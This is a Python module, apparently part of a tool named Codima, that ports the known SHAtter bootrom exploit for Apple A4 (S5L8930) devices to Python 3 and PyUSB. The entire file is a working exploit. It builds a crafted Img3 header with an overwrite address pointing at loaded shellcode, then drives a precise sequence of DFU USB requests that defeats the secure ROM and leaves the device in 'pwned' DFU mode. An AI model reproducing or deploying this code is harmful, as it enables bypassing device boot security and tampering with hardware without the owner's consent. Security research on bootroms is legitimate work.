"""SHAtter (segment overflow) for S5L8930 secure ROM DFU.

Ported from ipwndfu's SHAtter.py (posixninja, pod2g, axi0mX) to Python 3 +
PyUSB. The payload layout is byte-identical to the original.
SPDX-License-Identifier: GPL-3.0-or-later
"""

from __future__ import annotations

import struct
import time
from pathlib import Path

import usb.core

from . import dfu
from .util import CodimaError, log, package_data

SHELLCODE_ADDRESS = 0x8402F198
SUPPORTED_CPID = "CPID:8930"
REQUIRED_SRTG = "SRTG:[iBoot-574.4]"


def _shellcode_path() -> Path:
    path = package_data("SHAtter-shellcode.bin")
    if not path.exists():
        raise CodimaError(
            f"SHAtter shellcode missing at {path}; the installation is "
            "incomplete."
        )
    return path


def generate_payload() -> bytes:
    shellcode_address = SHELLCODE_ADDRESS + 1
    data = struct.pack("<40sI", b"\xF0" * 40, shellcode_address)
    tags = data + struct.pack(
        "<4s2I4s2I",
        b"SHSH"[::-1],
        12,
        0,
        b"CERT"[::-1],
        12,
        0,
    )
    header = struct.pack(
        "<4s3I4s",
        b"Img3"[::-1],
        20 + len(tags),
        len(tags),
        len(data),
        b"ibss"[::-1],
    )
    shellcode = _shellcode_path().read_bytes()
    if len(shellcode) > 1024:
        raise CodimaError("SHAtter shellcode is larger than expected")
    return header + tags + shellcode


def _acquire(serial_match: str | None = None, timeout: float = 8.0):
    deadline = time.time() + timeout
    while True:
        dev = usb.core.find(idVendor=dfu.APPLE_VID, idProduct=dfu.DFU_PID)
        if dev is not None:
            serial = dfu.serial_of(dev)
            if serial_match is None or serial_match in serial:
                return dev
        if time.time() >= deadline:
            raise CodimaError(
                "DFU device disappeared during the exploit. Re-enter DFU "
                "mode and try again."
            )
        time.sleep(0.05)


def is_pwned(serial: str) -> bool:
    return "PWND:[" in serial


def check_device(serial: str) -> None:
    if SUPPORTED_CPID not in serial:
        raise CodimaError(
            "This exploit only supports the S5L8930 (Apple A4). "
            f"Device serial: {serial}"
        )
    if REQUIRED_SRTG not in serial:
        raise CodimaError(
            "Device is not in SecureROM DFU mode (expected "
            f"{REQUIRED_SRTG}). Serial: {serial}"
        )


def exploit() -> bool:
    """Run SHAtter, returning True if the device starts pwned.

    Returns False when the device was already pwned before the call.
    """
    dev = dfu.acquire_dfu()
    serial = dfu.serial_of(dev)
    log(f"found {serial}")

    if is_pwned(serial):
        log("device is already in pwned DFU mode")
        dfu.release(dev)
        return False

    check_device(serial)
    log("running SHAtter (this takes a few seconds)")

    dfu.reset_counters(dev)
    dfu.get_data(dev, 0x40)
    dfu.usb_reset(dev)
    dfu.release(dev)

    dev = _acquire()
    dfu.request_image_validation(dev)
    dfu.release(dev)

    dev = _acquire()
    dfu.get_data(dev, 0x2C000)
    dfu.release(dev)

    time.sleep(0.5)

    dev = _acquire()
    dfu.reset_counters(dev)
    dfu.get_data(dev, 0x140)
    dfu.usb_reset(dev)
    dfu.release(dev)

    dev = _acquire()
    dfu.request_image_validation(dev)
    dfu.release(dev)

    dev = _acquire()
    dfu.send_data(dev, generate_payload())
    dfu.get_data(dev, 0x2C000)
    dfu.release(dev)

    time.sleep(0.5)

    dev = _acquire()
    serial = dfu.serial_of(dev)
    dfu.release(dev)

    if "PWND:[SHAtter]" not in serial:
        raise CodimaError(
            "SHAtter did not take. Re-enter DFU mode and retry; if it keeps "
            "failing, use a different USB port/cable."
        )

    log("device is now in pwned DFU mode")
    return True
